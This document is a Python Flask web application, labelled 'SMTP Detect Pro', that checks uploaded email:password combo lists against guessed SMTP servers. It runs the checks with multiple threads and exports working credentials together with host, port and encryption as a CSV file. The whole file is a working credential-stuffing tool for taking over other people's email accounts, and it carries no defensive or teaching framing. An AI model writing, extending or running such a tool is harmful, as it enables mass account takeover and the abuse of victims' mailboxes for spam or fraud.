from flask import Flask, render_template, request, session, redirect, url_for, send_file, jsonify
import io
import csv
import os
import logging
import smtplib
import socket
import dns.resolver
from typing import List, Dict
import time
from functools import wraps
import threading
import queue
import json
from datetime import datetime

# Set up logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

app = Flask(__name__)

# Simple config inside the file
class Config:
    SECRET_KEY = os.urandom(24).hex()
    MAX_CONTENT_LENGTH = 16 * 1024 * 1024  # 16MB max file size
    MAX_ENTRIES = 5000
    TIMEOUT = 10
    SMTP_TIMEOUT = 8
    WORKER_THREADS = 5  # Number of concurrent SMTP testers
    RESULTS_FILE = 'processing_results.json'

app.config.from_object(Config)

# Global variables for background processing
processing_queue = queue.Queue()
results_dict = {}
processing_active = False
current_job_id = None

# SMTP Testing Functions
def timeout_handler(func, args=(), kwargs={}, timeout=10):
    """Run function with timeout using threading"""
    result = [None]
    exception = [None]
    
    def target():
        try:
            result[0] = func(*args, **kwargs)
        except Exception as e:
            exception[0] = e
    
    thread = threading.Thread(target=target)
    thread.daemon = True
    thread.start()
    thread.join(timeout)
    
    if thread.is_alive():
        return {'valid': False, 'error': 'Operation timed out'}
    elif exception[0] is not None:
        return {'valid': False, 'error': f'Error: {str(exception[0])}'}
    else:
        return result[0]

def test_smtp_connection_simple(host: str, port: int, encryption: str, 
                               email: str, password: str) -> Dict:
    """Simple SMTP connection test with aggressive timeouts"""
    server = None
    try:
        socket.setdefaulttimeout(8)
        
        if encryption == 'ssl':
            server = smtplib.SMTP_SSL(host, port, timeout=8)
        else:
            server = smtplib.SMTP(host, port, timeout=8)
            if encryption == 'starttls':
                server.starttls()
        
        server.login(email, password)
        server.quit()
        
        return {
            'valid': True,
            'host': host,
            'port': port,
            'encryption': encryption
        }
        
    except smtplib.SMTPAuthenticationError:
        return {'valid': False, 'error': 'Authentication failed'}
    except (socket.timeout, smtplib.SMTPConnectError, smtplib.SMTPServerDisconnected):
        return {'valid': False, 'error': 'Connection failed'}
    except Exception as e:
        return {'valid': False, 'error': f'Error: {str(e)}'}
    finally:
        if server:
            try:
                server.quit()
            except:
                pass

def get_smtp_servers_for_domain(domain: str) -> List[str]:
    """Get SMTP servers for a domain"""
    common_servers = {
        'gmail.com': ['smtp.gmail.com'],
        'yahoo.com': ['smtp.mail.yahoo.com'],
        'outlook.com': ['smtp-mail.outlook.com'],
        'hotmail.com': ['smtp-mail.outlook.com'],
        'aol.com': ['smtp.aol.com'],
    }
    
    return common_servers.get(domain, [f'smtp.{domain}', f'mail.{domain}'])

def test_email_credentials(email: str, password: str) -> Dict:
    """Test email credentials with multiple SMTP configurations"""
    try:
        domain = email.split('@')[-1]
        servers = get_smtp_servers_for_domain(domain)
        
        # Test common configurations
        test_configs = [
            (587, 'starttls'),
            (465, 'ssl'),
            (25, 'none'),
        ]
        
        for host in servers:
            for port, encryption in test_configs:
                result = timeout_handler(
                    test_smtp_connection_simple,
                    args=(host, port, encryption, email, password),
                    timeout=10
                )
                
                if result.get('valid'):
                    return {
                        'valid': True,
                        'email': email,
                        'password': password,
                        'host': host,
                        'port': port,
                        'encryption': encryption,
                        'tested_at': datetime.now().isoformat()
                    }
        
        return {'valid': False, 'email': email, 'error': 'No valid configuration found'}
        
    except Exception as e:
        return {'valid': False, 'email': email, 'error': f'Test error: {str(e)}'}

def worker_thread(job_id):
    """Worker thread to process emails from queue"""
    global results_dict
    
    while processing_active:
        try:
            # Get item from queue with timeout
            item = processing_queue.get(timeout=1)
            if item is None:
                break
                
            line_num, line = item
            logger.info(f"Processing line {line_num}: {line}")
            
            if ':' in line:
                email, password = line.split(':', 1)
                email = email.strip()
                password = password.strip()
                
                if email and password and '@' in email:
                    result = test_email_credentials(email, password)
                    results_dict[job_id]['results'].append(result)
                    results_dict[job_id]['processed'] += 1
                    
                    # Save progress periodically
                    if results_dict[job_id]['processed'] % 50 == 0:
                        save_results_to_file(job_id)
                
            processing_queue.task_done()
            time.sleep(0.1)  # Small delay between tests
            
        except queue.Empty:
            continue
        except Exception as e:
            logger.error(f"Worker error: {str(e)}")
            continue

def save_results_to_file(job_id):
    """Save results to file for persistence"""
    try:
        with open(app.config['RESULTS_FILE'], 'w') as f:
            json.dump(results_dict, f)
    except Exception as e:
        logger.error(f"Error saving results: {str(e)}")

def load_results_from_file():
    """Load results from file"""
    global results_dict
    try:
        if os.path.exists(app.config['RESULTS_FILE']):
            with open(app.config['RESULTS_FILE'], 'r') as f:
                results_dict = json.load(f)
    except Exception as e:
        logger.error(f"Error loading results: {str(e)}")

def start_processing(job_id, emails):
    """Start background processing of emails"""
    global processing_active, results_dict, current_job_id
    
    processing_active = True
    current_job_id = job_id
    
    # Initialize results
    results_dict[job_id] = {
        'total': len(emails),
        'processed': 0,
        'valid': 0,
        'invalid': 0,
        'start_time': datetime.now().isoformat(),
        'results': []
    }
    
    # Add emails to queue
    for i, line in enumerate(emails):
        processing_queue.put((i + 1, line))
    
    # Start worker threads
    for _ in range(app.config['WORKER_THREADS']):
        thread = threading.Thread(target=worker_thread, args=(job_id,))
        thread.daemon = True
        thread.start()

# Flask Routes
@app.route('/', methods=['GET', 'POST'])
def index():
    global processing_active, current_job_id
    
    if request.method == 'POST':
        try:
            if processing_active:
                return render_template('index.html', error="Processing already in progress")
            
            if 'file' not in request.files:
                return render_template('index.html', error="No file selected")
            
            file = request.files['file']
            if file.filename == '':
                return render_template('index.html', error="No file selected")
                
            if file and file.filename.endswith('.txt'):
                content = file.read().decode('utf-8')
                if not content.strip():
                    return render_template('index.html', error="File is empty")
                
                emails = [line.strip() for line in content.splitlines() if line.strip()]
                if not emails:
                    return render_template('index.html', error="No valid entries found")
                
                # Validate email format
                valid_emails = []
                for line in emails:
                    if ':' in line and '@' in line.split(':', 1)[0]:
                        valid_emails.append(line)
                
                if not valid_emails:
                    return render_template('index.html', error="No valid email:password format found")
                
                # Start background processing
                job_id = datetime.now().strftime("%Y%m%d_%H%M%S")
                start_processing(job_id, valid_emails[:1000])  # Limit to 1000 emails
                
                return redirect(url_for('progress', job_id=job_id))
                    
            else:
                return render_template('index.html', error="Only .txt files are supported")
                
        except Exception as e:
            logger.error(f"Error in index route: {str(e)}")
            return render_template('index.html', error=f"Server error: {str(e)}")
    
    return render_template('index.html')

@app.route('/progress/<job_id>')
def progress(job_id):
    if job_id not in results_dict:
        return redirect(url_for('index'))
    
    progress_data = results_dict[job_id]
    percent_complete = (progress_data['processed'] / progress_data['total']) * 100 if progress_data['total'] > 0 else 0
    
    return render_template('progress.html', 
                         job_id=job_id,
                         total=progress_data['total'],
                         processed=progress_data['processed'],
                         percent_complete=round(percent_complete, 1),
                         valid=progress_data['valid'],
                         invalid=progress_data['invalid'])

@app.route('/progress_data/<job_id>')
def progress_data(job_id):
    if job_id not in results_dict:
        return jsonify({'error': 'Job not found'})
    
    progress_data = results_dict[job_id]
    percent_complete = (progress_data['processed'] / progress_data['total']) * 100 if progress_data['total'] > 0 else 0
    
    return jsonify({
        'total': progress_data['total'],
        'processed': progress_data['processed'],
        'percent_complete': round(percent_complete, 1),
        'valid': progress_data['valid'],
        'invalid': progress_data['invalid'],
        'completed': progress_data['processed'] >= progress_data['total']
    })

@app.route('/results/<job_id>')
def results(job_id):
    if job_id not in results_dict:
        return redirect(url_for('index'))
    
    if results_dict[job_id]['processed'] < results_dict[job_id]['total']:
        return redirect(url_for('progress', job_id=job_id))
    
    valid_count = sum(1 for r in results_dict[job_id]['results'] if r.get('valid'))
    results_dict[job_id]['valid'] = valid_count
    results_dict[job_id]['invalid'] = len(results_dict[job_id]['results']) - valid_count
    
    session['results'] = results_dict[job_id]['results']
    session['job_id'] = job_id
    
    return render_template(
        'results.html',
        results=results_dict[job_id]['results'],
        valid_count=valid_count,
        invalid_count=len(results_dict[job_id]['results']) - valid_count,
        job_id=job_id
    )

@app.route('/download/<job_id>')
def download(job_id):
    if job_id not in results_dict:
        return redirect(url_for('index'))
    
    try:
        output = io.StringIO()
        writer = csv.writer(output)
        writer.writerow(['Email', 'Password', 'SMTP Host', 'Port', 'Encryption', 'Status'])
        
        for result in results_dict[job_id]['results']:
            writer.writerow([
                result.get('email', ''),
                result.get('password', ''),
                result.get('host', 'N/A'),
                result.get('port', 'N/A'),
                result.get('encryption', 'N/A'),
                'VALID' if result.get('valid') else 'INVALID: ' + result.get('error', 'Unknown error')
            ])
        
        output.seek(0)
        return send_file(
            io.BytesIO(output.getvalue().encode('utf-8')),
            mimetype='text/csv',
            as_attachment=True,
            download_name=f'smtp_configs_{job_id}.csv'
        )
        
    except Exception as e:
        logger.error(f"Download error: {e}")
        return redirect(url_for('results', job_id=job_id))

@app.route('/cancel/<job_id>')
def cancel(job_id):
    global processing_active
    processing_active = False
    return redirect(url_for('index'))

# Load previous results on startup
load_results_from_file()

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    print(f"Starting SMTP Detect Pro on port {port}...")
    print(f"Maximum file size: {app.config['MAX_CONTENT_LENGTH'] / 1024 / 1024}MB")
    print(f"Worker threads: {app.config['WORKER_THREADS']}")
    app.run(host='0.0.0.0', port=port, debug=False, threaded=True)